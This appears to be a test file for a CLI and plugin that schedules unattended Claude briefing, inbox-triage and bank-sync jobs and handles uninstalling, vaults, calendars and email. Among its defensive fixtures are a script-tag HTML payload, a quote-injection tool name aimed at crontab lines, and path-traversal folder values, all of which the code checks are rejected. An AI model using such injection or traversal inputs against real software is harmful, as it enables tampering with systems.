  assert.deepEqual(studyJob(stu), { kind: 'study', time: '06:30', hour: 6, minute: 30, times: [{ time: '06:30', hour: 6, minute: 30 }], weekdays: [0, 1, 2, 3, 4, 5, 6] });
  assert.deepEqual(scheduledJobs(stu).map((j) => j.kind), ['morning', 'triage', 'study']);
  assert.equal(studyJob({ ...stu, study_scan_time: '' }), null, 'blank time: off');
  assert.equal(studyJob({ ...stu, study_scan_time: 'off' }), null);
  assert.ok(KINDS.includes('study'), 'installed/remove cover the study job');
  assert.deepEqual(claudeArgs('study', stu), ['-p', '/secretary:study scan scheduled', '--permission-mode', 'dontAsk', '--allowedTools', 'Bash(sec *)']);
  const sj = studyJob(stu);
  const sx = plist(sj, { ...ctx, settings: stu });
  assert.match(sx, /<string>com\.cwnaze\.claude-secretary\.briefing\.study<\/string>/);
  assert.match(sx, /<string>\/secretary:study scan scheduled<\/string>/);
  assert.equal((sx.match(/<key>Weekday<\/key>/g) || []).length, 7);
  assert.match(sx, /study-scan\.log/);
  const gx = plist(sj, { ...ctx, sec: '/opt/node/bin/sec', settings: stu });
  assert.match(gx, /<array>\n    <string>\/opt\/node\/bin\/sec<\/string>\n    <string>study<\/string>\n    <string>scan<\/string>\n  <\/array>/);
  assert.match(plist(jobs[0], { ...ctx, sec: '/opt/node/bin/sec' }), /<string>\/usr\/local\/bin\/claude<\/string>/, 'briefings always run claude');
  if (process.platform !== 'win32') {
    assert.match(cronLine(sj, { ...ctx, settings: stu }), /^30 6 \* \* 0,1,2,3,4,5,6 .*'-p' '\/secretary:study scan scheduled'.*# claude-secretary briefing study$/);
    assert.match(cronLine(sj, { ...ctx, sec: '/opt/node/bin/sec', settings: stu }), / '\/opt\/node\/bin\/sec' 'study' 'scan' >> /);
  }
  // Jobs that need the internet wait for it first (#126); the study scan doesn't. All are marked scheduled.
  const mx = plist(jobs[0], ctx);
  assert.match(mx, /<array>\n    <string>\/bin\/sh<\/string>\n    <string>-c<\/string>\n    <string>n=0; while/);
  assert.match(mx, /<key>SECRETARY_SCHEDULED<\/key><string>1<\/string>/);
  assert.doesNotMatch(sx, /\/bin\/sh/);
  assert.ok(!/['%]/.test(WAIT_FOR_NETWORK), 'the wait script fits inside a crontab line');
  if (process.platform !== 'win32') {
    assert.match(cronLine(jobs[0], ctx), /&& SECRETARY_SCHEDULED=1 (\w+=\d+ )*PATH='[^']+' '\/bin\/sh' '-c' 'n=0; while .*' 'claude-secretary-job' '\/usr\/local\/bin\/claude' '-p' /);
  }
  const xmlText = plist(jobs[0], { ...ctx, cwd: '/v/A&B' });
  assert.match(xmlText, /<string>com\.cwnaze\.claude-secretary\.briefing\.morning<\/string>/);
  assert.match(xmlText, /<string>\/v\/A&amp;B<\/string>/);
  assert.equal((xmlText.match(/<key>Weekday<\/key>/g) || []).length, 2);
});

test('schedule (#128): jobs that read connectors wait for them; an API-key login is flagged', () => {
  const st = defaultSettings(); // default connector inbox: the brief and triage read Gmail
  const [morning] = briefingJobs(st);
  const env = jobEnv(morning, { settings: st });
  assert.deepEqual(env, { SECRETARY_SCHEDULED: '1', MCP_CONNECTION_NONBLOCKING: '0', MCP_CONNECT_TIMEOUT_MS: '20000', CLAUDE_CODE_MCP_STARTUP_WAIT_MS: '20000' });
  assert.deepEqual(jobEnv(morning, { settings: { ...st, email_backend: 'none', email_inboxes: [] } }), { SECRETARY_SCHEDULED: '1' }, 'sec only: no wait');
  assert.deepEqual(jobEnv(bankJob(st, { plaidLinked: 1 }), { settings: st, sec: '/opt/node/bin/sec' }), { SECRETARY_SCHEDULED: '1' });
  const ctx = { claude: '/usr/local/bin/claude', cwd: '/v/Secretary', settings: st };
  const x = plist(morning, ctx);
  assert.match(x, /<key>MCP_CONNECTION_NONBLOCKING<\/key><string>0<\/string>/);
  assert.match(x, /<key>CLAUDE_CODE_MCP_STARTUP_WAIT_MS<\/key><string>20000<\/string>/);
  if (process.platform !== 'win32') assert.match(cronLine(morning, ctx), /&& SECRETARY_SCHEDULED=1 MCP_CONNECTION_NONBLOCKING=0 MCP_CONNECT_TIMEOUT_MS=20000 CLAUDE_CODE_MCP_STARTUP_WAIT_MS=20000 PATH=/);
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-cc-'));
  assert.deepEqual(connectorLoginWarnings([morning], st, { configDir: dir }), [], 'no settings file: nothing to say');
  fs.writeFileSync(path.join(dir, 'settings.json'), JSON.stringify({ apiKeyHelper: '/bin/key', env: { ANTHROPIC_API_KEY: 'x', OTHER: 'y' } }));
  const w = connectorLoginWarnings([morning], st, { configDir: dir });
  assert.equal(w.length, 2); assert.match(w[0], /apiKeyHelper/); assert.match(w[1], /ANTHROPIC_API_KEY/); assert.ok(!w.join().includes('OTHER'));
  assert.deepEqual(connectorLoginWarnings([morning], { ...st, email_backend: 'none', email_inboxes: [] }, { configDir: dir }), [], 'no connector jobs: nothing to say');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('schedule (#126): the network wait retries until claude.ai answers, then runs the job', { skip: process.platform === 'win32' }, () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-wait-'));
  const bin = path.join(dir, 'bin'); fs.mkdirSync(bin);
  const count = path.join(dir, 'count');
  // A curl that fails twice and then answers; a sleep that returns at once.
  fs.writeFileSync(path.join(bin, 'curl'), `#!/bin/sh\nn=$(cat "${count}" 2>/dev/null || echo 0); n=$((n+1)); echo $n > "${count}"; [ $n -ge 3 ]\n`, { mode: 0o755 });
  fs.writeFileSync(path.join(bin, 'sleep'), '#!/bin/sh\nexit 0\n', { mode: 0o755 });
  const env = { PATH: `${bin}:/usr/bin:/bin` };
  const r = spawnSync('/bin/sh', ['-c', WAIT_FOR_NETWORK, 'claude-secretary-job', 'echo', 'job ran'], { env, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.match(r.stdout, /waited for the network \(2 tries\)\njob ran\n$/);
  assert.equal(fs.readFileSync(count, 'utf8').trim(), '3');
  // Never online: gives up after its tries and runs the job anyway.
  fs.writeFileSync(path.join(bin, 'curl'), '#!/bin/sh\nexit 6\n', { mode: 0o755 });
  const off = spawnSync('/bin/sh', ['-c', WAIT_FOR_NETWORK, 'claude-secretary-job', 'echo', 'job ran'], { env, encoding: 'utf8' });
  assert.match(off.stdout, /\(40 tries\)\njob ran\n$/);
  // Online at once: no message, just the job.
  fs.writeFileSync(path.join(bin, 'curl'), '#!/bin/sh\nexit 0\n', { mode: 0o755 });
  assert.equal(spawnSync('/bin/sh', ['-c', WAIT_FOR_NETWORK, 'claude-secretary-job', 'echo', 'job ran'], { env, encoding: 'utf8' }).stdout, 'job ran\n');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('schedule (#66): inbox triage and bank sync jobs, unattended tools, hand-made jobs left alone', () => {
  const st = { ...defaultSettings(), briefing_morning: '08:30', briefing_evening: '17:00', work_start: '09:00', work_end: '17:00', hard_stop: '18:00', triage_every_hours: 2, work_days: ['mon', 'tue', 'wed', 'thu', 'fri'] };
  // Every 2 h from 09:00 to 17:00, minus slots within an hour of a brief (08:30, 17:00).
  assert.deepEqual(triageJob(st).times.map((t) => t.time), ['11:00', '13:00', '15:00']);
  assert.deepEqual(triageJob(st).weekdays, [1, 2, 3, 4, 5]);
  assert.equal(triageJob({ ...st, triage_every_hours: 0 }), null, '0: only with the briefs');
  assert.equal(triageJob({ ...st, email_backend: 'none', email_inboxes: [] }), null, 'no inbox: no triage');
  // Bank sync only while a bank is linked; every 4 hours from work_start to hard_stop.
  assert.equal(bankJob(st), null);
  assert.deepEqual(bankJob(st, { plaidLinked: 1 }).times.map((t) => t.time), ['09:00', '13:00', '17:00']);
  assert.deepEqual(scheduledJobs(st, { plaidLinked: 2 }).map((j) => j.kind), ['morning', 'evening', 'triage', 'bank']);
  // Brief and triage runs get the connector read/draft tools when briefing_allowed_tools is left at
  // its default; never a send or calendar write.
  const gm = { ...st, email_inboxes: ['g'], inbox_g_provider: 'connector', inbox_g_server: 'claude_ai_Gmail', calendar_backend: 'connector' };
  const args = claudeArgs('triage', gm);
  assert.equal(args[1], '/secretary:inbox triage scheduled');
  const tools = args.slice(args.indexOf('--allowedTools') + 1);
  assert.ok(tools.includes('Bash(sec *)') && tools.includes('mcp__claude_ai_Gmail__search_threads') && tools.includes('mcp__claude_ai_Gmail__create_draft'));
  assert.ok(tools.includes('mcp__claude_ai_Google_Calendar__list_events'));
  assert.ok(!tools.some((x) => /send|reply|forward|create_event|update_event|delete_event/.test(x)), tools.join());
  assert.deepEqual(unattendedTools({ ...gm, briefing_allowed_tools: ['Bash(sec *)', 'mcp__x__read_thing'] }), ['Bash(sec *)', 'mcp__x__read_thing'], 'a hand-set list wins');
  assert.deepEqual(claudeArgs('bank', gm).slice(-2), ['--allowedTools', 'Bash(sec *)']);
  const ctx = { claude: '/usr/local/bin/claude', cwd: '/v/Secretary', settings: gm };
  const bj = bankJob(gm, { plaidLinked: 1 });
  assert.match(plist(bj, { ...ctx, sec: '/opt/node/bin/sec' }), /<string>claude-secretary-job<\/string>\n    <string>\/opt\/node\/bin\/sec<\/string>\n    <string>plaid<\/string>\n    <string>sync<\/string>/, 'a global sec syncs without a model call, after the network wait');
  const tx = plist(triageJob(gm), ctx);
  assert.equal((tx.match(/<key>Weekday<\/key>/g) || []).length, 5 * 3, 'one interval per day and time');
  assert.match(tx, /inbox-triage\.log/);
  if (process.platform !== 'win32') assert.equal(cronLines(triageJob(gm), ctx).length, 3);
  for (const k of ['triage', 'bank']) assert.ok(KINDS.includes(k), `install/remove cover ${k}`);
});

test('CLI: briefing settings, schedule dry run and evening recap', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `timezone=${NY}`, '--set', 'briefing_evening=off').code, 0);
  assert.equal(loadConfigIn(home).settings.briefing_evening, '');
  let r = run('init', '--non-interactive', '--set', 'briefing_morning=7am');
  assert.equal(r.code, 1); assert.match(r.err, /briefing_morning must be HH:MM/);
  r = run('init', '--non-interactive', '--set', 'briefing_days=mon,funday');
  assert.equal(r.code, 1); assert.match(r.err, /funday/);
  assert.equal(run('init', '--non-interactive', '--set', "briefing_allowed_tools=Bash(sec *),mcp__x'y").code, 1);

  const show = run('schedule').json;
  assert.deepEqual(show.wanted.map((j) => j.kind), ['morning', 'triage']);
  const env = (sched) => spawnSync(process.execPath, [SEC, 'schedule', 'install', '--dry-run', '--claude', '/usr/local/bin/claude'], { env: { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '', SECRETARY_SCHEDULER: sched }, encoding: 'utf8' });
  if (process.platform !== 'win32') { // see the cron note in the schedule test
    const cron = JSON.parse(env('cron').stdout);
    assert.equal(cron.dry_run, true); assert.equal(cron.lines.length, 4, 'morning, and triage at 09:00, 12:00 and 15:00');
    assert.equal(cron.lines.filter((l) => l.includes("'/secretary:inbox triage scheduled'") && l.endsWith('# claude-secretary briefing triage')).length, 3);
  }
  const ld = JSON.parse(env('launchd').stdout);
  assert.ok(ld.files[0].file.startsWith(path.join(home, 'Library', 'LaunchAgents')));
  assert.equal(env('none').status, 1, 'unsupported platforms refuse');
  assert.ok(!fs.existsSync(path.join(home, 'Library')), 'dry run writes nothing');

  const today = new Intl.DateTimeFormat('en-CA', { timeZone: NY }).format(new Date());
  run('note', 'new', '--type', 'followup', '--title', 'Ship it', '--field', 'status=done', '--field', `completed=${today}`);
  run('note', 'new', '--type', 'followup', '--title', 'Old', '--field', 'status=done', '--field', 'completed=2020-01-01');
  run('note', 'new', '--type', 'briefing', '--title', `Briefing ${today}`, '--field', `date=${today}`, '--field', 'kind=morning');
  run('log', '--action', 'calendar_add', '--target', 'Lunch');
  const recap = run('briefing-data', '--recap').json.recap;
  assert.deepEqual(recap.completed.map((x) => x.title), ['Ship it']);
  assert.deepEqual(recap.created.map((x) => x.title).sort(), ['Old', 'Ship it'], 'briefings are not listed as new work');
  assert.ok(recap.log.some((x) => x.action === 'calendar_add'));
  assert.equal(run('briefing-data').json.recap, undefined);
  assert.equal(run('briefing-data', '--date', 'tomorrow').json.date > today, true);
  assert.equal(run('find', '--type', 'briefing', '--where', `date=${today}`, '--where', 'kind=morning').json.length, 1);
});

function loadConfigIn(home) { return withHome(home, loadConfig); }

// A temp HOME with a fake `claude` on PATH that logs its arguments, for `claude-secretary uninstall`.
function uninstallSandbox(...initArgs) {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-uninstall-'));
  const bin = path.join(home, 'bin'); fs.mkdirSync(bin);
  const calls = path.join(home, 'calls.log');
  fs.writeFileSync(path.join(bin, 'claude'), `#!/bin/sh\necho "$*" >> "${calls}"\necho 9.9.9\n`, { mode: 0o755 });
  // On Windows the CLI runs `claude` through cmd.exe, which finds claude.cmd before the real one.
  fs.writeFileSync(path.join(bin, 'claude.cmd'), `@echo off\r\necho %*>> "${calls}"\r\necho 9.9.9\r\n`);
  const env = { ...process.env, ...homeEnv(home), XDG_CACHE_HOME: path.join(home, '.cache'), SECRETARY_CONFIG: '', PATH: `${bin}${path.delimiter}${process.env.PATH}` };
  const CLI = path.join(here, '..', 'cli', 'claude-secretary.mjs');
  const cli = (...args) => spawnSync(process.execPath, [CLI, 'uninstall', ...args], { env, encoding: 'utf8', input: '' });
  const sec = (...args) => spawnSync(process.execPath, [SEC, ...args], { env, encoding: 'utf8' });
  sec('init', '--non-interactive', '--vault', path.join(home, 'V'), ...initArgs);
  return { home, calls, cli, sec };
}

test('CLI uninstall: removes plugin and marketplace, purges only with consent, never the vault', () => {
  const { home, calls, cli } = uninstallSandbox();
  const pointer = path.join(home, '.claude-secretary.json');
  const cache = path.join(home, '.cache', 'claude-secretary');
  fs.mkdirSync(path.join(cache, 'backups'), { recursive: true });

  let r = cli();
  assert.equal(r.status, 0, r.stderr);
  const log = fs.readFileSync(calls, 'utf8');
  assert.match(log, /plugin uninstall secretary@cwnaze --scope user/);
  assert.match(log, /plugin marketplace remove cwnaze --scope user/);
  assert.ok(fs.existsSync(pointer) && fs.existsSync(cache), 'no purge without --purge');

  fs.rmSync(calls);
  r = cli('--keep-marketplace', '--scope', 'project');
  assert.equal(r.status, 0);
  assert.doesNotMatch(fs.readFileSync(calls, 'utf8'), /marketplace remove/);
  assert.match(fs.readFileSync(calls, 'utf8'), /--scope project/);

  fs.rmSync(calls);
  r = cli('--purge');
  assert.equal(r.status, 1, 'non-interactive --purge needs --yes');
  assert.match(r.stderr, /--yes/);
  assert.ok(!fs.existsSync(calls), 'refused before doing anything');
  assert.ok(fs.existsSync(pointer));

  r = cli('--purge', '--yes');
  assert.equal(r.status, 0, r.stderr);
  assert.ok(!fs.existsSync(pointer) && !fs.existsSync(cache));
  assert.ok(fs.existsSync(path.join(home, 'V', 'Secretary', 'Settings.md')), 'vault untouched');
});

test('CLI uninstall: --remove-vault deletes only the secretary folder, --remove-ics the calendar file', () => {
  for (const mode of ['folders', 'tags']) {
    const { home, cli, sec } = uninstallSandbox('--set', `organize_by=${mode}`);
    const vault = path.join(home, 'V'); const ics = path.join(home, 'cal.ics');
    sec('init', '--non-interactive', '--set', `calendar_file=${ics}`);
    fs.writeFileSync(ics, 'BEGIN:VCALENDAR\r\nEND:VCALENDAR\r\n');
    sec('note', 'new', '--type', 'expense', '--title', 'Coffee', '--field', 'date=2026-11-10', '--field', 'amount=4');
    sec('note', 'new', '--type', 'person', '--title', 'Ana');
    fs.writeFileSync(path.join(vault, 'My note.md'), 'mine');

    let r = cli('--remove-vault');
    assert.equal(r.status, 1, 'non-interactive delete needs --yes');
    assert.ok(fs.existsSync(path.join(vault, 'Secretary', 'Settings.md')));

    r = cli('--remove-ics', '--yes');
    assert.equal(r.status, 0, r.stderr);
    assert.ok(!fs.existsSync(ics));
    assert.ok(fs.existsSync(path.join(vault, 'Secretary', 'Settings.md')), `${mode}: --remove-ics leaves the vault`);

    r = cli('--remove-vault', '--purge', '--yes');
    assert.equal(r.status, 0, r.stderr);
    assert.ok(!fs.existsSync(path.join(vault, 'Secretary')), `${mode}: secretary folder removed recursively`);
    assert.equal(fs.readFileSync(path.join(vault, 'My note.md'), 'utf8'), 'mine', 'notes outside the secretary folder survive');
    assert.ok(!fs.existsSync(path.join(home, '.claude-secretary.json')));
  }

  const { home, cli } = uninstallSandbox();
  fs.writeFileSync(path.join(home, '.claude-secretary.json'), JSON.stringify({ vault: path.join(home, 'V'), root: '.' }));
  const r = cli('--remove-vault', '--yes');
  assert.equal(r.status, 1);
  assert.match(r.stderr, /Refusing/);
  assert.ok(fs.existsSync(path.join(home, 'V')), 'never deletes the vault itself');
  assert.equal(cli('--remove-vault', '--purge', '--yes').status, 1);
  assert.equal(uninstallSandbox().cli('--remove-ics', '--yes').status, 0, 'no calendar_file: nothing to delete');
});

test('plugin manifests are consistent', () => {
  const root = path.join(here, '..');
  const plugin = JSON.parse(fs.readFileSync(path.join(root, '.claude-plugin', 'plugin.json'), 'utf8'));
  const market = JSON.parse(fs.readFileSync(path.join(root, '.claude-plugin', 'marketplace.json'), 'utf8'));
  const pkg = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8'));
  assert.equal(market.plugins[0].name, plugin.name);
  assert.equal(plugin.version, pkg.version, 'plugin.json and package.json versions must match');
  assert.ok(!/^(claude|anthropic)/.test(plugin.name), 'reserved prefix');
  // `npm install -g` puts both commands on PATH; each must be a shipped node script.
  for (const [name, rel] of Object.entries({ 'claude-secretary': 'cli/claude-secretary.mjs', sec: 'skills/secretary/scripts/sec.mjs' })) {
    assert.equal(pkg.bin[name], rel, `package.json bin.${name}`);
    assert.match(fs.readFileSync(path.join(root, rel), 'utf8'), /^#!\/usr\/bin\/env node\r?\n/, `${rel} needs a node shebang`);
    assert.ok(pkg.files.some((f) => rel.startsWith(f)), `${rel} must be in package.json files`);
  }
  const hooks = JSON.parse(fs.readFileSync(path.join(root, 'hooks', 'hooks.json'), 'utf8'));
  assert.equal(hooks.hooks.PreToolUse[0].matcher, 'mcp__.*');
  // Windows has no exec bit and can't run a shebang script directly; Claude Code runs it
  // there through Git Bash's sh, so do the same, and skip if sh isn't installed.
  const win = process.platform === 'win32';
  if (!win) assert.ok(fs.statSync(path.join(root, 'bin', 'sec')).mode & 0o111, 'bin/sec must be executable');
  const r = win
    ? spawnSync('sh', [path.join(root, 'bin', 'sec'), 'help'], { encoding: 'utf8' })
    : spawnSync(path.join(root, 'bin', 'sec'), ['help'], { encoding: 'utf8' });
  if (!(win && r.error?.code === 'ENOENT')) assert.equal(r.status, 0, r.stderr);
});

test('CLI: vaults finds Obsidian vaults in iCloud Drive (macOS and Windows layouts)', () => {
  const { home, run } = sandbox();
  const mk = (...p) => fs.mkdirSync(path.join(home, ...p), { recursive: true });
  mk('Library', 'Mobile Documents', 'iCloud~md~obsidian', 'Documents', 'Notes', '.obsidian');
  mk('Library', 'Mobile Documents', 'com~apple~CloudDocs', 'School', 'Vault', '.obsidian');
  mk('Library', 'Mobile Documents', 'com~apple~CloudDocs', 'Photos', 'NotAVault');
  mk('iCloudDrive', 'iCloud~md~obsidian', 'WinVault', '.obsidian');
  mk('iCloudDrive', 'Work', '.obsidian');
  const r = run('vaults');
  assert.equal(r.code, 0, r.err);
  const paths = r.json.map((v) => path.relative(home, v.path)).sort();
  assert.deepEqual(paths, [
    path.join('Library', 'Mobile Documents', 'com~apple~CloudDocs', 'School', 'Vault'),
    path.join('Library', 'Mobile Documents', 'iCloud~md~obsidian', 'Documents', 'Notes'),
    path.join('iCloudDrive', 'Work'),
    path.join('iCloudDrive', 'iCloud~md~obsidian', 'WinVault'),
  ].sort());
  assert.ok(r.json.every((v) => v.icloud));
  const empty = sandbox().run('vaults');
  assert.deepEqual(empty.json, [], 'no iCloud folders → nothing found, no error');
});

test('apple: EventKit rows map to the occurrences() event shape', () => {
  assert.equal(appleSupported('linux'), false);
  assert.equal(appleSupported('win32'), false);
  assert.equal(appleSupported('darwin'), true);
  const [busy, free, cancelled] = mapAppleEvents([
    { uid: 'a', summary: 'Lecture', location: 'CAR 0100', calendar: 'Class Times', start: 1794509700, end: 1794512700, allDay: false, availability: 0, status: 1, recurring: true },
    { uid: 'b', summary: 'Holiday', location: '', calendar: 'US Holidays', start: 1794460000, end: 1794546400, allDay: true, availability: 1, status: 0, recurring: false },
    { uid: 'c', summary: 'Gone', location: '', calendar: '', start: 1794509700, end: 1794512700, allDay: false, availability: 0, status: 3, recurring: false },
  ]);
  assert.deepEqual(busy, { uid: 'a', summary: 'Lecture', location: 'CAR 0100', allDay: false, description: undefined, url: undefined, status: undefined, transparent: false, ours: false, source: 'apple:Class Times', recurring: true, start: 1794509700000, end: 1794512700000 });
  assert.equal(free.transparent, true);
  assert.equal(free.location, undefined);
  assert.equal(cancelled.status, 'CANCELLED');
  assert.equal(cancelled.source, 'apple:calendar');
});

test('apple (#129): a read with access saves 14 days; a run without access uses that copy', () => {
  const keep = process.env.XDG_CACHE_HOME;
  process.env.XDG_CACHE_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-apple-'));
  try {
    const H = 3600000; const now = Date.UTC(2026, 11, 21, 12);
    const ev = (uid, h) => ({ uid, summary: uid, start: now + h * H, end: now + (h + 1) * H });
    const calls = [];
    const granted = (from, to) => { calls.push([from, to]); return [ev('today', 2), ev('in3days', 72), ev('in20days', 480)].filter((e) => e.end > from && e.start < to); };
    const denied = () => { throw new AppleAccessError('Apple Calendar access is not_determined.', 'not_determined'); };
    // No copy yet and no access: a scheduled run says why, an interactive one keeps the old message.
    assert.throws(() => appleEventsWithCache(now, now + 24 * H, { read: denied, now, scheduled: true }), /scheduled runs can't read Calendar\.app directly.*no saved copy/);
    assert.throws(() => appleEventsWithCache(now, now + 24 * H, { read: denied, now, scheduled: false }), /access is not_determined/);
    // A read with access returns its own window and saves the next 14 days (a second read).
    const r = appleEventsWithCache(now, now + 24 * H, { read: granted, now });
    assert.deepEqual(r.events.map((e) => e.uid), ['today']);
    assert.equal(r.warning, undefined);
    assert.equal(calls.length, 2);
    const saved = JSON.parse(fs.readFileSync(appleCachePath(), 'utf8'));
    assert.deepEqual(saved.events.map((e) => e.uid), ['today', 'in3days']);
    if (process.platform !== 'win32') assert.equal(fs.statSync(appleCachePath()).mode & 0o777, 0o600);
    // Within the hour no second read.
    appleEventsWithCache(now, now + 24 * H, { read: granted, now: now + 10 * 60000 });
    assert.equal(calls.length, 3);
    // Next morning, from launchd: the copy, with its age.
    const later = now + 18 * H;
    const s = appleEventsWithCache(now + 60 * H, now + 84 * H, { read: denied, now: later, scheduled: true });
    assert.deepEqual(s.events.map((e) => e.uid), ['in3days']);
    assert.match(s.warning, /Apple Calendar from a saved copy \(18 h ago\): scheduled runs start without an app/);
    // Other calendars asked for than the copy holds: not used.
    assert.throws(() => appleEventsWithCache(now, now + 24 * H, { read: denied, now: later, calendars: ['Work'], scheduled: true }), /no saved copy/);
    // Any other error still throws.
    assert.throws(() => appleEventsWithCache(now, now + H, { read: () => { throw new Error('osascript failed: boom'); }, now }), /boom/);
  } finally {
    fs.rmSync(process.env.XDG_CACHE_HOME, { recursive: true, force: true });
    if (keep === undefined) delete process.env.XDG_CACHE_HOME; else process.env.XDG_CACHE_HOME = keep;
  }
});

test('CLI: calendar_apple setting is validated, names are a list', () => {
  const { home, run } = sandbox();
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', 'calendar_apple=yes').code, 1);
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', 'calendar_apple=off', '--set', 'calendar_apple_names=Work, Class Times').code, 0);
  const s = run('config').json.settings;
  assert.equal(s.calendar_apple, 'off');
  assert.deepEqual(s.calendar_apple_names, ['Work', 'Class Times']);
});

test('folder_<type>: file into folders the vault already has, and see the notes there (#27)', () => {
  const { home, run } = sandbox();
  const vault = path.join(home, 'V');
  fs.mkdirSync(path.join(vault, '04 People', 'Personal'), { recursive: true });
  fs.writeFileSync(path.join(vault, '04 People', 'Personal', 'Jane Doe.md'), '---\ncreated: 2026-01-01\n---\nMet at the club.\n');
  fs.writeFileSync(path.join(vault, '04 People', 'Bob Typed.md'), '---\ntype: person\nemail: bob@example.com\n---\n');
  fs.writeFileSync(path.join(vault, '04 People', 'Other Kind.md'), '---\ntype: reference\n---\n'); // not a Secretary type: the folder decides
  assert.equal(run('init', '--non-interactive', '--vault', vault, '--set', 'folder_person=04 People', '--set', `timezone=${NY}`).code, 0);
  assert.ok(!fs.existsSync(path.join(vault, 'Secretary', 'People')), 'no empty twin of a mapped folder');
  assert.ok(fs.existsSync(path.join(vault, 'Secretary', 'Meetings')), 'unmapped types keep their folders');

  const people = run('find', '--type', 'person').json;
  const byTitle = Object.fromEntries(people.map((p) => [p.title, p]));
  assert.deepEqual(Object.keys(byTitle).sort(), ['Bob Typed', 'Jane Doe', 'Other Kind']);
  assert.equal(byTitle['Jane Doe'].type_from_folder, true);
  assert.equal(byTitle['Bob Typed'].type_from_folder, undefined);
  assert.equal(byTitle['Jane Doe'].path, path.join('04 People', 'Personal', 'Jane Doe.md'));

  const made = run('note', 'new', '--type', 'person', '--title', 'New Person');
  assert.equal(made.code, 0, made.err);
  assert.equal(made.json.created, path.join('04 People', 'New Person.md'));
  assert.equal(run('find', '--type', 'person').json.length, 4);
  assert.equal(run('find', '--type', 'meeting').json.length, 0, 'mapped notes stay their own type');
  assert.ok(run('check').json.ok.some((x) => /person notes go in your folder 04 People/.test(x)));

  // Only folders inside the vault, and only real note types.
  for (const bad of ['folder_person=../outside', 'folder_person=/abs/path', 'folder_person=.', 'folder_person=./', 'folder_widget=Stuff']) {
    const r = run('init', '--non-interactive', '--set', bad);
    assert.equal(r.code, 1, bad);
  }
  assert.equal(run('init', '--non-interactive', '--set', 'folder_meeting=03 Meetings').code, 0);
  assert.ok(run('check').json.problems.some((p) => /folder_meeting: 03 Meetings doesn't exist/.test(p)));
});

test('feeds: kept in the pointer file, never in the synced Settings.md (#28)', () => {
  const { home, run } = sandbox();
  const secret = 'https://gist.githubusercontent.com/u/0123456789abcdef0123456789abcdef/raw/cal.ics';
  const vault = path.join(home, 'V');
  const pointer = path.join(home, '.claude-secretary.json');
  const settingsFile = path.join(vault, 'Secretary', 'Settings.md');
  assert.equal(run('init', '--non-interactive', '--vault', vault, '--set', `calendar_feeds=${secret}`).code, 0);
  assert.deepEqual(JSON.parse(fs.readFileSync(pointer, 'utf8')).calendar_feeds, [secret]);
  assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('gist.githubusercontent'), 'no feed URL in the vault');
  assert.equal(loadConfigIn(home).settings.calendar_feeds[0], secret);
  if (process.platform !== 'win32') assert.equal(fs.statSync(pointer).mode & 0o777, 0o600);

  // Re-running init keeps the feeds without being given them again.
  assert.equal(run('init', '--non-interactive', '--set', 'timezone=America/Chicago').code, 0);
  assert.deepEqual(loadConfigIn(home).settings.calendar_feeds, [secret]);

  // A Settings.md from before the move still works, is flagged, and init moves it out.
  const legacy = 'webcal://p01-caldav.icloud.com/published/2/legacysecret';
  fs.writeFileSync(pointer, JSON.stringify({ vault, root: 'Secretary' }));
  fs.writeFileSync(settingsFile, setNoteFields(fs.readFileSync(settingsFile, 'utf8'), { calendar_feeds: [legacy] }));
  assert.deepEqual(loadConfigIn(home).settings.calendar_feeds, [legacy]);
  assert.ok(run('check').json.problems.some((p) => /calendar_feeds is in Settings\.md/.test(p)));
  assert.equal(run('init', '--non-interactive').code, 0);
  assert.deepEqual(JSON.parse(fs.readFileSync(pointer, 'utf8')).calendar_feeds, [legacy]);
  assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('legacysecret'));
  assert.ok(!run('check').json.problems.some((p) => /calendar_feeds/.test(p)));

  // A pointer that already has the key (even empty) doesn't hide or delete a feed in Settings.md.
  const added = 'https://example.com/added-by-hand.ics';
  fs.writeFileSync(pointer, JSON.stringify({ vault, root: 'Secretary', calendar_feeds: [] }));
  fs.writeFileSync(settingsFile, setNoteFields(fs.readFileSync(settingsFile, 'utf8'), { calendar_feeds: [added] }));
  assert.deepEqual(loadConfigIn(home).settings.calendar_feeds, [added]);
  assert.equal(run('init', '--non-interactive').code, 0);
  assert.deepEqual(JSON.parse(fs.readFileSync(pointer, 'utf8')).calendar_feeds, [added]);
  assert.ok(!fs.readFileSync(settingsFile, 'utf8').includes('added-by-hand'));
});

// ---------- Resend email backend (#4) ----------
const RKEY = 're_TestKey_0123456789abcdef';

// A fetch stand-in that records requests and answers from a script; no network.
function mockFetch(reply) {
  const calls = [];
  const f = async (url, init = {}) => {
    calls.push({ url, method: init.method, headers: init.headers, body: init.body ? JSON.parse(init.body) : undefined });
    const { status = 200, json } = reply(url, init) || {};
    return new Response(JSON.stringify(json ?? {}), { status, headers: { 'content-type': 'application/json' } });
  };
  return { f, calls };
}

test('resend: request shape for send, list and read', async () => {
  const { f, calls } = mockFetch((url) => (url.includes('/receiving/') ? { json: { id: 'r1', from: 'x@y.co', subject: 'S', html: '<p>Hi <b>there</b></p><script>bad()</script>', headers: { a: 1 }, download_url: 'https://x' } }
    : url.includes('/receiving') ? { json: { object: 'list', has_more: false, data: [] } } : { json: { id: 'e1' } }));
  const c = createResend({ key: RKEY, fetch: f, base: 'https://api.test/' });
  const payload = buildSendPayload({ from: 'Me <me@example.com>', to: 'a@b.co, c@d.co', cc: 'e@f.co', subject: ' Hi ', text: 'Body' });
  assert.deepEqual(payload, { from: 'Me <me@example.com>', to: ['a@b.co', 'c@d.co'], subject: 'Hi', cc: ['e@f.co'], text: 'Body' });
  assert.deepEqual(await c.send(payload, { idempotencyKey: 'k1' }), { id: 'e1' });
  assert.equal(calls[0].url, 'https://api.test/emails');
  assert.equal(calls[0].method, 'POST');
